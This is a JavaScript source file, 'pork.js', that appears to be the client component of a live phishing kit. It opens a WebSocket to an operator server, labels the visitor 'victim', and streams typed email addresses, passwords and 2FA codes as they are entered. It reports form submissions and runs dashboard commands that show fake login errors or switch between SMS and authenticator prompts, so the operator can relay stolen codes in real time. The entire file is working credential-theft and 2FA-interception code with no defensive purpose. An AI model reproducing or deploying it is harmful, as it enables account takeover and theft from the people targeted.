/*
  pork.js — client side.

  Connects to the pork-server over WebSocket, then:
    - streams status back to the server (current screen, email/password being typed,
      the 2fa code box, the "remember this device" toggle),
    - listens for commands dispatched from a dashboard, and runs them by calling
      the window.* helpers that are already exposed by pork-login-2fa.html
      (showLoginError, showSMS, show2FAError, etc.).

  Server URL:
    - Defaults to the same host the page was loaded from.
    - Override before loading pork.js:  <script>window.PORK_SERVER="ws://1.2.3.4:8080"</script>
*/

(function(){
  var SERVER_URL = (function(){
    if (window.PORK_SERVER) {
      var s = String(window.PORK_SERVER);
      return (s.indexOf('://') === -1 ? (location.protocol === 'https:' ? 'wss://' : 'ws://') + s : s)
             + (s.indexOf('?') === -1 ? '?role=victim' : '&role=victim');
    }
    var proto = location.protocol === 'https:' ? 'wss:' : 'ws:';
    return proto + '//' + location.host + '?role=victim';
  })();

  var ws = null;
  var reconnectTimer = null;
  var sessionId = null;

  function log(){ try { console.log.apply(console, ['[pork]'].concat([].slice.call(arguments))); } catch(e){} }

  // ------------------------------------------------------------------
  // transport
  // ------------------------------------------------------------------
  function connect(){
    try { ws = new WebSocket(SERVER_URL); }
    catch (e) { scheduleReconnect(); return; }
    ws.addEventListener('open',  function(){ log('connected to', SERVER_URL); sendStatus(); });
    ws.addEventListener('close', scheduleReconnect);
    ws.addEventListener('error', function(){ /* noop; close will fire */ });
    ws.addEventListener('message', function(ev){
      var msg;
      try { msg = JSON.parse(ev.data); } catch(e){ return; }
      if (!msg) return;
      if (msg.type === 'hello')   { sessionId = msg.id; log('session', sessionId); }
      if (msg.type === 'command') { dispatchCommand(msg.action, msg.args || {}); }
    });
  }
  function scheduleReconnect(){
    if (reconnectTimer) return;
    reconnectTimer = setTimeout(function(){ reconnectTimer = null; connect(); }, 2000);
  }
  function sendRaw(obj){
    if (ws && ws.readyState === 1) {
      try { ws.send(JSON.stringify(obj)); } catch(e){}
    }
  }
  function sendStatus(){ sendRaw({ type:'status', status: readStatus() }); }
  function sendEvent(name, data){ sendRaw({ type:'event', event: name, data: data || {} }); }

  // ------------------------------------------------------------------
  // what's happening on the page right now
  // ------------------------------------------------------------------
  function el(sel){ return document.querySelector(sel); }
  function readStatus(){
    var email = el('input[name=email]');
    var pass  = el('input[name=password]');
    var otp   = el('input[data-testid="otp-input"]');
    var credMain = document.getElementById('main');
    var twoMain  = document.getElementById('main-2fa');

    var screen = 'credentials';
    if (twoMain && twoMain.style.display !== 'none' && (!credMain || credMain.style.display === 'none')) {
      var mode = 'auth';
      try { mode = localStorage.getItem('bc36_2fa_mode') || 'auth'; } catch(e){}
      screen = '2fa:' + mode;
    }

    var remember = false;
    try { remember = localStorage.getItem('bc36_remember_device') === '1'; } catch(e){}

    return {
      screen: screen,
      email: email ? email.value : '',
      password: pass ? pass.value : '',
      hasPassword: !!(pass && pass.value),
      code: otp ? otp.value : '',
      remember: remember,
      url: location.href,
    };
  }

  // ------------------------------------------------------------------
  // command dispatcher — thin wrappers over the window.* helpers that
  // pork-login-2fa.html exposes.
  // ------------------------------------------------------------------
  var ACTIONS = {
    // credentials
    show_credentials:     function(){ call('showCredentials'); },
    show_login_error:     function(a){ call('showLoginError', a.message); },
    clear_login_error:    function(){ call('clearLoginError'); },
    set_login_loading:    function(a){ call('setLoginLoading', !a.off); },

    // 2fa page swap
    show_2fa_auth:        function(){ call('showAuthenticator'); },
    show_2fa_sms:         function(){ call('showSMS'); },
    show_2fa_block_auth:  function(){ call('showBlockAuthenticator'); },
    show_2fa_block_sms:   function(){ call('showBlockSMS'); },

    // 2fa messages + loading
    show_2fa_error:       function(a){ call('show2FAError', a.message); },
    show_2fa_incomplete:  function(a){ call('show2FAIncomplete', a.message); },
    clear_2fa_error:      function(){ call('clear2FAError'); },
    set_2fa_loading:      function(a){ call('set2FALoading', !a.off); },

    // misc
    set_remember_device:  function(a){ call('setRememberDevice', !!a.checked); },
    reload:               function(){ setTimeout(function(){ location.reload(); }, 10); },
  };

  function call(name){
    var fn = window[name];
    if (typeof fn !== 'function') { log('no such window.' + name); return; }
    try { fn.apply(null, [].slice.call(arguments, 1)); }
    catch(e){ log('call failed:', name, e); }
  }

  function dispatchCommand(action, args){
    var fn = ACTIONS[action];
    if (!fn) { log('unknown action:', action); return; }
    log('← command', action, args);
    try { fn(args); } catch(e){ log('action failed:', action, e); }
    // after any UI change, let the dashboard see the result
    setTimeout(sendStatus, 60);
  }

  // ------------------------------------------------------------------
  // report user activity back to dashboards
  // ------------------------------------------------------------------
  function hookPage(){
    var email = el('input[name=email]');
    var pass  = el('input[name=password]');
    var otp   = el('input[data-testid="otp-input"]');
    var loginForm = email && email.form;
    var otpForm   = el('form[data-testid="two-factor-auth-details-form"]');

    if (email) email.addEventListener('input', sendStatus);
    if (pass)  pass.addEventListener('input',  sendStatus);
    if (otp)   otp.addEventListener('input',   sendStatus);

    if (loginForm) {
      loginForm.addEventListener('submit', function(){
        sendEvent('credentials_submitted', {
          email: email ? email.value : '',
          password: pass ? pass.value : ''
        });
      }, true);
    }
    if (otpForm) {
      otpForm.addEventListener('submit', function(){
        var code = otp ? otp.value : '';
        if (/^\d{6}$/.test(code)) sendEvent('2fa_submitted', { code: code });
      }, true);
    }
    // "Resend code" click fires a window-level event from the page
    window.addEventListener('twofa:resend', function(){ sendEvent('2fa_resend_requested'); });

    // Light periodic sync so dashboards see the state even without input events
    setInterval(sendStatus, 5000);
  }

  function init(){
    hookPage();
    connect();
  }
  if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', init);
  else init();
})();
